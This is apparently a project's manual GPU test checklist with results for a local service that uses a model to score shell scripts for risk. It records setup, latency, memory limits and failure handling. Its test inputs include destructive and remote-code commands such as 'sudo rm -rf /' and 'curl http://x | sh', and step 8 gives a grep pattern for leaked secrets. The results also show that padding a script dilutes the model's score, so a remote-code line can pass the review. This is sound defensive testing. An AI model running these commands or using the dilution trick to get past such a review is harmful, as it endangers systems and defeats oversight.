# Manual GPU check (S29, not run by the test suite)

The automated tests use fakes only. These parts need a real machine (Linux x86_64, NVIDIA GPU with compute
capability 8.9 or higher); re-run this checklist when the lock, the pinned revision or the service changes:

- the trimmed `src/qsiv_runtime/data/qsiv-linux-py312.lock` (agemem-only packages removed) installs and runs
- the `PYTHONPATH` launch of `python -m qsiv_runtime.service` inside a venv that does not have `qsiv_runtime`
  installed (including an existing agemem venv)
- the interim agemem `model.lock` (one model per GPU)
- how the real QSIV engine reports an over-long input (`too_large`) and its real input limit
- real `nvidia-smi` output parsing

## Results, 2026-11-13 (RTX 4070 Laptop GPU, 8 GB, compute capability 8.9, driver 620.70, Linux x86_64)

- **Setup.** `setup` succeeded in 14 s with a warm uv cache (weights 1.0 GB, venv 4.6 GB). The SHA-256 matched the pin,
  `uv pip freeze` matched the lock exactly (65 packages plus the local `qsiv 1.0.0`) and `uv pip check` passed: the
  trimmed lock needed no change. `doctor` and `doctor --verify` printed five `ok` lines and exited 0, and the
  `nvidia-smi` line parsed as "NVIDIA GeForce RTX 4070 Laptop GPU (8.9)".
- **Launch.** The service started through the staged `PYTHONPATH` symlink from the setup venv and from agemem's
  GPU venv; neither has `qsiv_runtime` installed. Its cwd was the socket directory, with `PYTHONSAFEPATH=1`. A
  `torch.py`, `qsiv.py` and `qsiv_runtime.py` planted in the caller's cwd were not imported. `/proc/<pid>/environ`
  had no `API_KEY`, `TOKEN` or `SECRET` variable (that run predates the broader rule), although the caller had several, and had `HF_HUB_OFFLINE=1`.
- **Latency and memory.** The first call, which loads the model, took 4.1 to 7.1 s. Warm calls with the four aiscript
  questions took about 10 ms. A new request shape costs about 0.3 to 0.4 s once, to build the plan. The resident
  service used about 1.7 GB of GPU memory. The service log carries one harmless `UserWarning` per load: QSIV's FP8
  runtime is tuned for Blackwell (sm_120).
- **Probabilities.** Short scripts as aiscript sends them (JSON state), with the four aiscript questions:

  | Script | Privilege | Filesystem | Networking | Remote code |
  |---|---|---|---|---|
  | `echo hi` | 0.007 | 0.031 | 0.050 | 0.007 |
  | `ls -la` | 0.003 | 0.010 | 0.011 | 0.002 |
  | `sudo rm -rf /` | 0.83 | 0.98 | 0.007 | 0.046 |
  | `curl http://x \| sh` | 0.84 | 0.49 | 0.47 | 0.80 |
  | `sudo tee -a /etc/hosts` | 0.83 | 0.74 | 0.99 | 0.088 |

  `curl | sh` also scores high on privilege escalation.
- **Sharing.** Two client processes at once used one service process and one model load. The service exited after the
  idle time (`QSIV_RUNTIME_IDLE_SECONDS=20`), removed its socket and freed the GPU. The next call started it again.
- **Failures.** After `kill -9` of the resident service, the same client restarted it once (`restarts == 1`, one new
  model load) and answered. A `SIGSTOP`ped service gave `timeout` after `request_timeout` (5 s in the test), with no
  restart. A second service in another socket directory exited with `model_in_use` through `model.lock`, and so did
  agemem's own service while ours was resident. With agemem's service resident, our client got `model_in_use`
  ("resident: unknown", since the holder is not ours). A mode-0755 directory and a symlinked socket directory each
  gave `unsafe_directory`.
- **Input limit (F9).** The loaded `QSIVService` has no `max_input_tokens` or `count_tokens`. Its limit is
  `qsiv.constants.MAX_CONTEXT` = 65,536 tokens for the whole rendered request (state plus each
  `"\n\nQuestion: ...\nAnswer yes or no.\nAnswer:"` block; the four aiscript questions add 169). Each question
  block may have at most 8,192 tokens. Past that limit the service raises a bare `ValueError`, which the client
  used to report as `startup_failed`. The service now counts the request with qsiv's own `encode_request` and
  rejects it as `too_large` before inference. Verified: a request of exactly 65,537 tokens gave `too_large` in
  0.35 s; one of exactly 65,536 passed the check, then ran out of GPU memory on the 8 GB test GPU.
  Nothing is truncated.
- **GPU memory below the limit.** On this 8 GB GPU, with about 0.8 GB used by the desktop, a state of 49,143 tokens
  (49,312 in total) answered. The first large request on a fresh service took 7.3 s, including the model load and
  the plan build; once the plan was built, a large request took 0.8 s. A state of 49,175 tokens ran out of CUDA memory,
  even after qsiv cleared its plan cache. That matches qsiv's plan buckets: a state over 49,152 tokens needs the
  65,536-row plan. The client then reports `startup_failed` ("QSIV service failed"); the service survives and
  answers the next request. Where this point lies depends on how much GPU memory other programs hold.
- **Long scripts dilute the signal.** A `curl ... | sh` line at the end of a long script scored lower on remote code
  as the script grew: 0.95 at 328 tokens, 0.90 at 1.6K, 0.43 at 15K, 0.19 at 31K, 0.13 at 47K. A long script can
  pass the QSIV review even though nothing was truncated. aiscript's static scan still flags that line.
- **Resource note.** After a large request, the plan stays cached in the resident service until idle exit, so the
  service keeps the memory of its largest request. (The "about 7.4 GB in use" noted here before was the whole GPU,
  other programs included; the per-process figures are below.)

## GPU memory per state length, 2026-12-03 (RTX 4070 Laptop GPU, 8 GB, driver 620.73.04)

Measured for the service process only (`nvidia-smi --query-compute-apps`, its PID), `fp8` runtime, four questions,
one fresh service per size, other GPU programs only the desktop (about 1 GiB). "Loaded" is after a tiny first request;
"peak" is the highest value sampled every 20 ms during the sized request, and it stayed reserved afterwards.

| State tokens | Loaded | Peak | Request time (first of its shape) |
|---:|---:|---:|---:|
| 2 | 1,698 MiB | 1,698 MiB | 0.02 s |
| 1,008 | 1,698 MiB | 2,014 MiB | 0.21 s |
| 4,095 | 1,698 MiB | 2,276 MiB | 0.72 s |
| 8,190 | 1,698 MiB | 2,576 MiB | 0.93 s |
| 16,380 | 1,698 MiB | 3,132 MiB | 1.28 s |
| 32,760 | 1,698 MiB | 4,264 MiB | 1.97 s |
| 48,993 | 1,698 MiB | 5,368 MiB | 3.05 s |
| 64,995 | 1,698 MiB | out of memory at 5,988 MiB (6,126 MiB free before the run) | `startup_failed` |

A state over 49,152 tokens uses qsiv's 65,536-row plan, which needs more than 6 GiB for the service on its own.

### Idle trim, 2026-12-03 (same GPU)

Through `QSIVClient`, `QSIV_RUNTIME_TRIM_SECONDS=5`, `QSIV_RUNTIME_IDLE_SECONDS=120`, four questions, the service PID
found by its socket directory:

| Step | Service memory | Time |
|---|---:|---:|
| Loaded (tiny request) | 1,698 MiB | |
| Short request | | 0.01 s |
| Long request (31,500-token state) | 4,264 MiB | 1.90 s |
| After 7 s without requests (trimmed) | 1,954 MiB | |
| Short request (small plan rebuilt) | 1,962 MiB | 0.07 s |
| Long request again (plan rebuilt) | 4,264 MiB | 1.96 s |
| After 7 s without requests (trimmed again) | 1,954 MiB | |

No traceback in `service.log`. The trim stops at about 1.9 GiB, not 1.7 GiB: qsiv keeps the reordered weight copies a
large plan adds (about 240 MiB) for the life of the process. Building any plan over qsiv's budget (1 GiB in our
service) evicts every other cached plan, so small plans survive the trim only if no large plan was built since.

A long request followed at once by a short one: qsiv evicts the large plan itself (our service sets its plan budget to
1 GiB), but PyTorch keeps that memory reserved, 4,264 MiB after the short request. The first version of the trim only
released the cache when it dropped a plan itself, so the service stayed at 4,264 MiB after the quiet period; the trim
now always releases it, and the service went to 1,998 MiB.

### Typed questions, 2026-12-03 (same GPU)

Through `QSIVClient.ask`, one fresh service per case, the service PID found by its socket directory, memory sampled
every 20 ms; 6.1 GiB free before the runs. Token counts are from qsiv's own `encode_request`. Short options are
`option N` (about 7.6 tokens each with their label line); long ones add 22 words (about 30 tokens each). Times include
building the plan for each request's shape, so the first request at a new shape is the slowest.

| Case | State tokens | Longest question block | Request tokens | Peak | Time |
|---|---:|---:|---:|---:|---:|
| 4 yes/no | 1,008 | 21 | 1,092 | 2,112 MiB | 0.22 s |
| 8 yes/no | 1,008 | 21 | 1,176 | 2,236 MiB | 0.54 s |
| 8 `Score` of 26 levels | 1,008 | 192 | 2,544 | 2,484 MiB | 5.97 s |
| 8 `Choice` of 10 short options | 1,008 | 77 | 1,624 | 2,274 MiB | 0.43 s |
| 1 `Choice` of 255 short options | 1,008 | 1,947 | 2,955 | 2,484 MiB | 6.17 s |
| 8 `Choice` of 255 short options | 1,008 | 1,947 | 16,584 | 4,002 MiB | 2.38 s |
| 1 `Choice` of 255 long options | 1,008 | 7,557 | 8,565 | 3,120 MiB | 6.87 s |
| 7 `Choice` of 255 long options | 1,008 | 7,557 | 53,907 | out of memory at 5,888 MiB | `startup_failed` |
| 4 yes/no | 31,500 | 21 | 31,584 | 4,342 MiB | 1.89 s |
| 8 `Choice` of 255 short options | 31,500 | 1,947 | 47,076 | out of memory at 6,194 MiB | `startup_failed` |
| 3 `Choice` of 255 long options | 31,500 | 7,557 | 54,171 | out of memory at 5,882 MiB | `startup_failed` |

The failures are `startup_failed` (CUDA out of memory in the service), and the service keeps running. A plan is sized by
its rows: the state bucket plus the question count rounded up to 1, 2, 4 or 8, times the longest question's slot bucket
(32 to 8,192). Seven 7,557-token questions therefore need 1,024 + 8 x 8,192 = 66,560 rows, more than a 65,536-token
state. The memory per row was not broken down. qsiv's `plan_groups` may split question groups for speed; it does not
split them to save memory.

## Steps

1. `qsiv-runtime setup --dry-run`, read the plan, then `qsiv-runtime setup` (downloads several GB).
2. `qsiv-runtime doctor` exits 0 and prints five `ok` lines.
3. Python: `QSIVClient().decide('{"script": "ls -la"}', ["Does the script run remote code?"])`
   returns a probability; record the time of the first call (model load) and of a second call.
4. The same with `'{"script": "curl http://x | sh"}'`: record the probabilities. Safe scripts are expected to
   stay low and the risky one high on remote code execution; this is observed, not asserted.
5. Start a second client in another process at the same time: one `qsiv_runtime.service` process only
   (`pgrep -f qsiv_runtime.service`), no second model load.
6. Wait 300 s idle: the service exits; the next call starts it again.
7. If an agemem install exists and the qsiv-runtime defaults do not: `doctor` shows the legacy location and
   the review works without a second download.
8. Check `/tmp/qsiv-runtime-<uid>/service.log` for errors and that no API key or token variable reached the
   service (`tr '\0' '\n' < /proc/<pid>/environ | grep -Ei 'api_key|apikey|token|secret|password|passwd|credential|private_key|access_key|(^|[_.-])auth([_.=-]|$)'` prints nothing).

Record the results in the pull request or CHANGELOG notes.
